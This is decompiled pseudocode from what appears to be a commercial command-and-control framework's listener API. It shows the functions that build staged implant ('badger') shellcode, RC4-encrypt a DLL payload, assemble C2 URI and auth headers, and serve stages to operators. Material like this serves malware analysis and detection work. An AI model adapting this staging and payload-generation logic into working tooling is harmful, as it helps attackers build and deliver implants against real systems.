      runtime.panicdottypeE(*(_QWORD *)v190._0, &`RTYPE_[]string`, &`RTYPE_interface {}`);
    v47 = *(_QWORD *)(v190._0 + 8LL);
    if ( *(_QWORD *)(v47 + 8) != 0 )
    {
      v48 = *(__int64 **)v47;
      v49 = v48[1];
      v50 = *v48;
    }
    else
    {
      v49 = 0;
      v50 = 0;
    }
  }
  else
  {
    v191 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "c2_auth", 7);
    if ( v191._1 != 0 )
    {
      if ( *(RTYPE **)v191._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v191._0, &RTYPE_string, &`RTYPE_interface {}`);
      v51 = *(__int64 **)(v191._0 + 8LL);
      v52 = *v51;
      v53 = v51[1];
    }
    else
    {
      v53 = 0;
      v52 = 0;
    }
    v54 = v52;
    v49 = v53;
    v50 = v54;
  }
  v117 = v49;
  v159 = v50;
  v157 = qword_B59780;
  v115 = qword_B59788;
  v192 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "c2_uri", 6);
  if ( v192._1 != 0 )
  {
    v55 = *(_QWORD **)(v192._0 + 8LL);
    if ( *(RTYPE **)v192._0 == &`RTYPE_[]string` )
    {
      v56 = (_QWORD *)*v55;
      v57 = v55[1];
    }
    else
    {
      v58 = main.interface2slice(*(_QWORD *)v192._0, (__int64)v55);
      v57 = v59;
      v56 = v58;
    }
    if ( v57 != 0 )
    {
      v60 = v56[1];
      v61 = (_BYTE *)*v56;
      if ( v60 != 0 && *v61 == 47 )
      {
        v193 = runtime.concatstring2(0, 0, 0, v61, v60);
        v98 = v193._0;
        v99 = v193._1;
      }
      else
      {
        v194 = runtime.concatstring3(0, 0, 0, L"/", 1, v61, v60);
        v98 = v194._0;
        v99 = v194._1;
      }
    }
    else
    {
      v99 = 0;
      v98 = 0;
    }
  }
  else
  {
    v99 = 0;
    v98 = 0;
  }
  v105 = v99;
  v147 = v98;
  v195 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "request_headers", 15);
  if ( v195._1 != 0 )
  {
    if ( *(RTYPE **)v195._0 == &`RTYPE_map[string]interface {}` )
      v63 = *(_QWORD *)(v195._0 + 8LL);
    else
      v63 = 0;
    if ( *(RTYPE **)v195._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v169, 0, sizeof(v169));
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v63, v169);
      v65 = 0;
      for ( i = 0; ; i = v149 )
      {
        v107 = v65;
        v149 = i;
        if ( v169[0] == 0 )
          break;
        if ( *(RTYPE **)v169[1] != &RTYPE_string )
          runtime.panicdottypeE(*(_QWORD *)v169[1], &RTYPE_string, &`RTYPE_interface {}`);
        runtime.concatstring3(
          v140,
          *(_QWORD *)v169[0],
          *(_QWORD *)(v169[0] + 8LL),
          &unk_84BFCD,
          2,
          **(_QWORD **)(v169[1] + 8LL),
          *(_QWORD *)(*(_QWORD *)(v169[1] + 8LL) + 8LL));
        v218 = runtime.stringtoslicebyte(v141);
        v208 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v218._0, v218._1, v218._2);
        v209 = runtime.concatstring3(0, v149, v107, v208._0, v208._1, &unk_90EFE0, 1);
        v149 = v209._0;
        v107 = v209._1;
        runtime.mapiternext(v169);
        v65 = v107;
      }
      if ( v65 != 0 )
      {
        v96 = runtime.memequal(v65 + i - 1, &unk_90EFE0, 1);
        i = v149;
        v95 = v96;
        v65 = v107;
      }
      else
      {
        v95 = 0;
      }
      if ( v95 != 0 )
      {
        v97 = v65 - 1;
        if ( v65 == 0 )
          runtime.panicSliceAlen(0, v64, -1);
      }
      else
      {
        v97 = v65;
      }
      v67 = v97;
    }
    else
    {
      v67 = 0;
      i = 0;
    }
  }
  else
  {
    v67 = 0;
    i = 0;
  }
  v107 = v67;
  v149 = i;
  v79 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v79 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v79);
  v210 = runtime.stringtoslicebyte(v139);
  v196 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v210._0, v210._1, v210._2);
  v167 = v196._0;
  v127 = v196._1;
  v211 = runtime.stringtoslicebyte(v138);
  v197 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v211._0, v211._1, v211._2);
  v166 = v197._0;
  v126 = v197._1;
  v212 = runtime.stringtoslicebyte(v137);
  v198 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v212._0, v212._1, v212._2);
  v165 = v198._0;
  v125 = v198._1;
  v213 = runtime.stringtoslicebyte(v136);
  v199 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v213._0, v213._1, v213._2);
  v164 = v199._0;
  v124 = v199._1;
  v214 = runtime.stringtoslicebyte(v135);
  v200 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v214._0, v214._1, v214._2);
  qmemcpy(v170, unk_91D060, sizeof(v170));
  v170[0]._0 = v152;
  v170[0]._1 = v110;
  v170[2]._0 = v150;
  v170[2]._1 = v108;
  v170[4]._0 = v167;
  v170[4]._1 = v127;
  v170[6]._0 = v166;
  v170[6]._1 = v126;
  v170[8]._0 = v165;
  v170[8]._1 = v125;
  v170[10]._0 = v164;
  v170[10]._1 = v124;
  v170[12] = v200;
  v170[14]._0 = v158;
  v170[14]._1 = v116;
  v170[16]._0 = v148;
  v170[16]._1 = v106;
  v170[18]._0 = v156;
  v170[18]._1 = v114;
  v170[20]._0 = v155;
  v170[20]._1 = v113;
  v170[22]._0 = v146;
  v170[22]._1 = v104;
  v170[24]._0 = v159;
  v170[24]._1 = v117;
  v170[26]._0 = v157;
  v170[26]._1 = v115;
  v170[28]._0 = v147;
  v170[28]._1 = v105;
  v170[30]._0 = v149;
  v170[30]._1 = v107;
  v144 = runtime.concatstrings(v134, v170, 32, 32)._0;
  v215 = runtime.stringtoslicebyte(v133);
  v216 = main.rc4EncryptDllToBytes((uint8 *)v215._0, v215._1, v215._2, qword_B59A30, qword_B59A38, qword_B59A40);
  v100 = v216._0;
  v101 = v216._2;
  v80 = qword_B59A38 + v216._1;
  if ( v216._2 < (unsigned __int64)(qword_B59A38 + v216._1) )
  {
    v123 = qword_B59A38 + v216._1;
    v100 = runtime.growslice(qword_B59A38, &RTYPE_uint8);
    v81 = v123;
  }
  else
  {
    v81 = qword_B59A38 + v216._1;
  }
  v122 = v101;
  v163 = v100;
  v121 = v80;
  runtime.memmove(v100 + v81 - qword_B59A38, qword_B59A30, qword_B59A38);
  v82 = v102;
  if ( v102 == 3 )
  {
    v83 = (_DWORD *)v142;
    if ( *(_WORD *)v142 == 29810 && *(_BYTE *)(v142 + 2) == 108 )
    {
      if ( v103 == 3 && *(_WORD *)v143 == 13944 && *(_BYTE *)(v143 + 2) == 52 )
      {
        v219 = main.bytes_to_opcode64(v163, v121, v122, 1);
        v144 = v219._0;
        v84 = (_QWORD *)runtime.mapaccess1_faststr(
                          &`RTYPE_map[string]map[string][]uint8`,
                          qword_B59158,
                          "stage_zero_rtl",
                          14);
        v85 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v84, &unk_84C120, 3);
        v201 = main.convert_shellcode(*v85, v85[1], v85[2], 0);
        runtime.concatstring3(v132, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v144, v219._1, v201._0, v201._1);
      }
      else
      {
        v202 = main.bytes_to_opcode86(v163, v121, v122, 1);
        v144 = v202._0;
        v86 = (_QWORD *)runtime.mapaccess1_faststr(
                          &`RTYPE_map[string]map[string][]uint8`,
                          qword_B59158,
                          "stage_zero_rtl",
                          14);
        v87 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v86, &unk_84C11D, 3);
        v203 = main.convert_shellcode(*v87, v87[1], v87[2], 0);
        runtime.concatstring3(v131, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v144, v202._1, v203._0, v203._1);
      }
      goto LABEL_131;
    }
  }
  else
  {
    v83 = (_DWORD *)v142;
  }
  if ( v102 == 4 && *v83 == 1953063287 )
  {
    if ( v103 == 3 && *(_WORD *)v143 == 13944 && *(_BYTE *)(v143 + 2) == 52 )
    {
      v220 = main.bytes_to_opcode64(v163, v121, v122, 1);
      v144 = v220._0;
      v88 = (_QWORD *)runtime.mapaccess1_faststr(
                        &`RTYPE_map[string]map[string][]uint8`,
                        qword_B59158,
                        "stage_zero_wait",
                        15);
      v89 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v88, &unk_84C120, 3);
      v204 = main.convert_shellcode(*v89, v89[1], v89[2], 0);
      runtime.concatstring3(v130, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v144, v220._1, v204._0, v204._1);
    }
    else
    {
      v205 = main.bytes_to_opcode86(v163, v121, v122, 1);
      v144 = v205._0;
      v90 = (_QWORD *)runtime.mapaccess1_faststr(
                        &`RTYPE_map[string]map[string][]uint8`,
                        qword_B59158,
                        "stage_zero_wait",
                        15);
      v91 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v90, &unk_84C11D, 3);
      v206 = main.convert_shellcode(*v91, v91[1], v91[2], 0);
      runtime.concatstring3(v129, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v144, v205._1, v206._0, v206._1);
    }
  }
LABEL_131:
  strings.Replace(2, 0, v82, &unk_84BFF9, 0, -1);
  v217 = runtime.stringtoslicebyte(v128);
  v145 = v217._0;
  v93 = `encoding/hex.Decode`(v217._0, v217._1, v92, v217._2, v217._2);
  if ( v217._2 < v93 )
    runtime.panicSliceAcap(v93, v94, v93);
  if ( v94 == 0 )
  {
    v207 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v145, v93, v217._2);
    v69 = v207._1;
    v70 = v207._0;
    v71 = v162;
    v68 = v120;
    goto LABEL_109;
  }
  runtime.newproc(off_8956A0);
  result._0 = v162;
  result._1 = v120;
  result._2 = 0;
  result._3 = 0;
  return result;
}


/* ---- main.br_stage_builder.func1  @ ./brute_listener_api.go:3566  ---- */
// main.br_stage_builder.func1
__int64 __golang main.br_stage_builder.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error generating staged badger", 30);
}


/* ---- main.br_get_stage  @ ./brute_listener_api.go:3575  ---- */
// main.br_get_stage
__int64 __golang main.br_get_stage(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  __int64 *v11; // rcx
  _QWORD *v12; // rax
  __int64 v13; // rdx
  void **v14; // r11
  __int64 v15; // rax
  __int64 v16; // rcx
  _QWORD *v17; // rax
  void *v18; // r9
  __int64 v19; // rax
  __int64 v20; // rsi
  _QWORD *v21; // rax
  void *v22; // rcx
  _QWORD *v23; // rax
  void *v24; // rcx
  __int64 v25; // rbx
  uint8 *v26; // rax
  RTYPE **v27; // rax
  RTYPE *v28; // rsi
  void **v29; // r11
  __int64 v30; // rax
  void *v31; // r8
  _QWORD *v32; // rax
  void *v33; // rbx
  void **v34; // r11
  unsigned __int32 v35; // r8d
  bool v36; // zf
  unsigned __int32 v37; // edx
  __int64 v38; // rcx
  const char *v39; // rdx
  __int64 v40; // rdi
  __int64 v41; // rsi
  _QWORD *v42; // rax
  __int64 v43; // rdx
  void **v44; // r11
  _QWORD *v45; // rax
  __int64 v46; // rdx
  void **v47; // r11
  _QWORD *v48; // rax
  void *v49; // rcx
  __int64 v50; // rax
  uint8 *v51; // rcx
  __int64 result; // rax
  uint8 *v53; // rcx
  void **v54; // r11
  __int64 v55; // rbx
  _QWORD *v56; // rax
  void *v57; // rcx
  void **v58; // r11
  _QWORD *v59; // rax
  __int64 v60; // rsi
  void **v61; // r11
  _QWORD *v62; // rax
  void *v63; // rcx
  char v64; // bl
  char v65; // [rsp+3Eh] [rbp-10Ah]
  unsigned __int8 v66; // [rsp+3Fh] [rbp-109h]
  __int64 v67; // [rsp+40h] [rbp-108h]
  RTYPE *v68; // [rsp+48h] [rbp-100h]
  __int64 v69; // [rsp+50h] [rbp-F8h]
  __int64 v70; // [rsp+50h] [rbp-F8h]
  __int64 v71; // [rsp+58h] [rbp-F0h]
  __int64 v72; // [rsp+58h] [rbp-F0h]
  __int64 v73; // [rsp+60h] [rbp-E8h]
  __int64 v74; // [rsp+68h] [rbp-E0h]
  RTYPE *v75; // [rsp+70h] [rbp-D8h]
  __int64 v76; // [rsp+78h] [rbp-D0h]
  __int64 v77; // [rsp+80h] [rbp-C8h]
  void *v78; // [rsp+88h] [rbp-C0h]
  RTYPE *v79; // [rsp+90h] [rbp-B8h] BYREF
  __int64 v80; // [rsp+98h] [rbp-B0h]
  __int64 v81; // [rsp+A0h] [rbp-A8h]
  void *v82; // [rsp+A8h] [rbp-A0h]
  uint8 *v83; // [rsp+B0h] [rbp-98h]
  __int64 v84; // [rsp+B8h] [rbp-90h]
  const char *v85; // [rsp+C0h] [rbp-88h]
  __int64 v86; // [rsp+C8h] [rbp-80h]
  __int64 v87; // [rsp+D0h] [rbp-78h]
  __int64 v88; // [rsp+D8h] [rbp-70h]
  _QWORD v89[13]; // [rsp+E0h] [rbp-68h] BYREF
  __int64 v90; // [rsp+150h] [rbp+8h]
  __int64 v91; // [rsp+158h] [rbp+10h]
  __int64 v92; // [rsp+160h] [rbp+18h]
  `struct { F uintptr; .autotmp_52 string }` *`p_struct { F uintptr; .autotmp_52 string }`; // 0:rax.8
  __QWORD__BYTE v94; // 0:kr00_16.16
  __QWORD__BYTE v95; // 0:kr10_16.16
  __QWORD__BYTE v96; // 0:kr20_16.16
  __QWORD__BYTE v97; // 0:kr30_16.16
  _2__QWORDs v98; // 0:kr50_16.16
  _4__QWORDs v99; // 0:kr60_32.32

  while ( (unsigned __int64)&v79 <= *(_QWORD *)(v3 + 16) )
  {
    v90 = a1;
    v91 = a2;
    v92 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v90;
    a2 = v91;
    a3 = v92;
  }
  v88 = a2;
  v87 = a3;
  v76 = a1;
  v77 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v86 = runtime.convT64(v76);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v86;
    *v10 = (void *)v86;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v86;
  }
  v8[1] = v9;
  v94 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v87, "listener_name", 13);
  if ( v94._1 != 0 )
  {
    if ( *(RTYPE **)v94._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v94._0, &RTYPE_string, &`RTYPE_interface {}`);
    v11 = *(__int64 **)(v94._0 + 8LL);
    v81 = *v11;
    v69 = v11[1];
    v86 = runtime.convTstring(v81, v69);
    v12 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "listener_name", 13);
    *v12 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v14 = runtime.gcWriteBarrier2();
      v13 = v86;
      *v14 = (void *)v86;
      v14[1] = (void *)v12[1];
    }
    else
    {
      v13 = v86;
    }
    v12[1] = v13;
    v15 = v69;
    v16 = v81;
  }
  else
  {
    v15 = 0;
    v16 = 0;
  }
  v70 = v15;
  v81 = v16;
  v95 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v87, "build", 5);
  if ( v95._1 != 0 )
  {
    if ( *(RTYPE **)v95._0 != &RTYPE_bool )
      runtime.panicdottypeE(*(_QWORD *)v95._0, &RTYPE_bool, &`RTYPE_interface {}`);
    v66 = **(_BYTE **)(v95._0 + 8LL);
    v17 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "build", 5);
    *v17 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v18 = (void *)v17[1];
      *runtime.gcWriteBarrier1() = v18;
    }
    v17[1] = (char *)&unk_B2D6C0 + 8 * v66;
    if ( v66 != 0 )
    {
      v97 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v87, "save_path", 9);
      if ( v97._1 != 0 )
      {
        v68 = *(RTYPE **)v97._0;
        v79 = *(RTYPE **)(v97._0 + 8LL);
        v27 = (RTYPE **)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "save_path", 9);
        *v27 = v68;
        if ( dword_B89DB0 != 0 )
        {
          v29 = runtime.gcWriteBarrier2();
          v28 = v79;
          *v29 = v79;
          v29[1] = v27[1];
        }
        else
        {
          v28 = v79;
        }
        v27[1] = v28;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v30 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v81, v70);
        v75 = *(RTYPE **)v30;
        if ( *(RTYPE **)v30 == &`RTYPE_map[string]interface {}` )
          v31 = *(void **)(v30 + 8);
        else
          v31 = nullptr;
        v82 = v31;
        v32 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v87, "profile", 7);
        *v32 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v34 = runtime.gcWriteBarrier2();
          v33 = v82;
          *v34 = v82;
          v34[1] = (void *)v32[1];
        }
        else
        {
          v33 = v82;
        }
        v32[1] = v33;
        v35 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( v35 != 0 )
        {
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v35);
          v36 = v75 == &`RTYPE_map[string]interface {}`;
          v33 = v82;
        }
        else
        {
          v36 = v75 == &`RTYPE_map[string]interface {}`;
        }
        if ( v36 )
        {
          if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          {
            `sync.(*Mutex).lockSlow`(&stru_B898E8);
            v33 = v82;
          }
          v64 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v33, "dnshost-lntdll", 7)._1;
          v37 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          if ( v37 != 0 )
          {
            v65 = v64;
            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v37);
            v64 = v65;
          }
          if ( v64 != 0 )
          {
            v25 = 0;
            v26 = nullptr;
            v38 = 39;
            v39 = "Dns Over Https does not support staging";
            v40 = 0;
            v41 = 0;
          }
          else
          {
            v99 = main.br_stage_builder(v81, v70, v87);
            v26 = (uint8 *)v99._0;
            v25 = v99._1;
            v40 = v99._3;
            v39 = nullptr;
            v41 = v99._2;
            v38 = 0;
          }
        }
        else
        {
          v25 = 0;
          v26 = nullptr;
          v38 = 0;
          v39 = nullptr;
          v40 = 0;
          v41 = 0;
        }
        v73 = v40;
        v84 = v41;
        if ( v25 != 0 )
        {
          if ( v68 != &RTYPE_string )
            runtime.panicdottypeE(v68, &RTYPE_string, &`RTYPE_interface {}`);
          v74 = v38;
          v85 = v39;
          v98 = runtime.concatstring2(0, v26, v25, v79->Size_, v79->PtrBytes);
          v26 = (uint8 *)v98._0;
          v25 = v98._1;
          v38 = v74;
          v39 = v85;
          v41 = v84;
          v40 = v73;
        }
        v71 = v25;
        v83 = v26;
        if ( v38 != 0 )
        {
          v86 = runtime.convTstring(v39, v38);
          v42 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "error", 5);
          *v42 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v44 = runtime.gcWriteBarrier2();
            v43 = v86;
            *v44 = (void *)v86;
            v44[1] = (void *)v42[1];
          }
          else
          {
            v43 = v86;
          }
          v42[1] = v43;
          v26 = v83;
          v25 = v71;
          v41 = v84;
          v40 = v73;
        }
        if ( v40 != 0 )
        {
          v86 = runtime.convTstring(v41, v40);
          v45 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "stage", 5);
          *v45 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v47 = runtime.gcWriteBarrier2();
            v46 = v86;
            *v47 = (void *)v86;
            v47[1] = (void *)v45[1];
          }
          else
          {
            v46 = v86;
          }
          v45[1] = v46;
          v48 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "status", 6);
          *v48 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v49 = (void *)v48[1];
            *runtime.gcWriteBarrier1() = v49;
          }
          v48[1] = &unk_B2D6C8;
          v26 = v83;
          v25 = v71;
        }
      }
      else
      {
        v25 = 0;
        v26 = nullptr;
      }
    }
    else
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v19 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v81, v70);
      if ( *(RTYPE **)v19 == &`RTYPE_map[string]interface {}` )
        v20 = *(_QWORD *)(v19 + 8);
      else
        v20 = 0;
      if ( *(RTYPE **)v19 == &`RTYPE_map[string]interface {}` )
      {
        v96 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "dnshost-lntdll", 7);
        if ( v96._1 != 0 )
        {
          v21 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "error", 5);
          *v21 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v22 = (void *)v21[1];
            *runtime.gcWriteBarrier1() = v22;
          }
          v21[1] = &sDnsOverHttpsDo;
        }
        else
        {
          v80 = runtime.makemap_small(v96._0);
          memset(v89, 0, 96);
          runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59108, v89);
          while ( v89[0] != 0 )
          {
            v67 = *(_QWORD *)v89[1];
            v78 = *(void **)(v89[1] + 8LL);
            v56 = (_QWORD *)runtime.mapassign_faststr(
                              &`RTYPE_map[string]interface {}`,
                              v80,
                              *(_QWORD *)v89[0],
                              *(_QWORD *)(v89[0] + 8LL));
            *v56 = v67;
            if ( dword_B89DB0 != 0 )
            {
              v58 = runtime.gcWriteBarrier2();
              v57 = v78;
              *v58 = v78;
              v58[1] = (void *)v56[1];
            }
            else
            {
              v57 = v78;
            }
            v56[1] = v57;
            runtime.mapiternext(v89);
          }
          v59 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "payload_config", 14);
          *v59 = &`RTYPE_map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v61 = runtime.gcWriteBarrier2();
            v60 = v80;
            *v61 = (void *)v80;
            v61[1] = (void *)v59[1];
          }
          else
          {
            v60 = v80;
          }
          v59[1] = v60;
          v62 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "status", 6);
          *v62 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v63 = (void *)v62[1];
            *runtime.gcWriteBarrier1() = v63;
          }
          v62[1] = &unk_B2D6C8;
        }
      }
      else
      {
        v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v77, "error", 5);
        *v23 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v24 = (void *)v23[1];
          *runtime.gcWriteBarrier1() = v24;
        }
        v23[1] = &sInvalidListene;
      }
      v55 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v55 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v55);
      v25 = 0;
      v26 = nullptr;
    }
    v51 = v26;
    v50 = v25;
  }
  else
  {
    v50 = 0;
    v51 = nullptr;
  }
  v72 = v50;
  v83 = v51;
  result = main.write_websocket(v88, v77);
  if ( v72 != 0 )
  {
    `p_struct { F uintptr; .autotmp_52 string }` = (`struct { F uintptr; .autotmp_52 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_52 string }`);
    `p_struct { F uintptr; .autotmp_52 string }`->.F = (uintptr)main.br_get_stage.func1;
    `p_struct { F uintptr; .autotmp_52 string }`->.autotmp_52.len = v72;
    if ( dword_B89DB0 != 0 )
    {
      v54 = runtime.gcWriteBarrier1();
      v53 = v83;
      *v54 = v83;
    }
    else
    {
      v53 = v83;
    }
    `p_struct { F uintptr; .autotmp_52 string }`->.autotmp_52.str = v53;
    return runtime.newproc(`p_struct { F uintptr; .autotmp_52 string }`);
  }
  return result;
}


/* ---- main.br_get_stage.func1  @ ./brute_listener_api.go:3641  ---- */


/* ---- main.br_set_stage  @ ./brute_listener_api.go:3645  ---- */
// main.br_set_stage
__int64 __golang main.br_set_stage(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  __int64 v11; // rcx
  __int64 v12; // rdx
  _QWORD *v13; // rax
  __int64 *v14; // rcx
  _QWORD *v15; // rax
  __int64 v16; // rdx
  void **v17; // r11
  __int64 v18; // rdx
  __int64 v19; // rdx
  __int64 v20; // rsi
  _QWORD *v21; // rax
  __int64 *v22; // rdx
  _QWORD *v23; // rax
  void *v24; // r8
  __int64 v25; // rbx
  _QWORD *v26; // rax
  void *v27; // rcx
  _QWORD *v29; // rax
  __int64 v30; // rdx
  void **v31; // r11
  _QWORD *v32; // rax
  __int64 v33; // rdx
  void **v34; // r11
  _QWORD *v35; // rax
  _QWORD *v36; // rax
  __int64 v37; // rcx
  void **v38; // r11
  __int64 v39; // rbx
  __int64 v40; // rax
  __int64 v41; // rax
  _QWORD *v42; // rax
  void *v43; // rcx
  __int64 v44; // rbx
  __int64 v45; // [rsp+0h] [rbp-90h]
  __int64 v46; // [rsp+8h] [rbp-88h]
  __int64 v47; // [rsp+10h] [rbp-80h]
  __int64 v48; // [rsp+18h] [rbp-78h]
  __int64 v49; // [rsp+18h] [rbp-78h]
  __int64 v50; // [rsp+20h] [rbp-70h]
  __int64 v51; // [rsp+28h] [rbp-68h]
  __int64 v52; // [rsp+30h] [rbp-60h]
  _BYTE *v53; // [rsp+38h] [rbp-58h]
  __int64 v54; // [rsp+48h] [rbp-48h]
  __int64 v55; // [rsp+50h] [rbp-40h]
  __int64 v56; // [rsp+50h] [rbp-40h]
  __int64 v57; // [rsp+50h] [rbp-40h]
  __int64 v58; // [rsp+50h] [rbp-40h]
  __int64 v59; // [rsp+58h] [rbp-38h] BYREF
  __int64 v60; // [rsp+60h] [rbp-30h]
  __int128 v61; // [rsp+68h] [rbp-28h] BYREF
  __int128 v62; // [rsp+78h] [rbp-18h]
  __int64 v63; // [rsp+98h] [rbp+8h]
  __int64 v64; // [rsp+A0h] [rbp+10h]
  __int64 v65; // [rsp+A8h] [rbp+18h]
  `struct { F uintptr; .autotmp_37 string }` *`p_struct { F uintptr; .autotmp_37 string }`; // 0:rax.8
  __QWORD__BYTE v67; // 0:kr10_16.16
  __QWORD__BYTE v68; // 0:kr30_16.16
  __QWORD__BYTE v69; // 0:kr40_16.16
  __QWORD__BYTE v70; // 0:kr50_16.16
  _2__QWORDs v71; // 0:kr60_16.16

  while ( (unsigned __int64)&v59 <= *(_QWORD *)(v3 + 16) )
  {
    v63 = a1;
    v64 = a2;
    v65 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v63;
    a2 = v64;
    a3 = v65;
  }
  v60 = a2;
  v59 = a3;
  v48 = a1;
  v50 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v50, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v50, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v55 = runtime.convT64(v48);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v50, "task", 4);
  *v8 = &RTYPE_int;
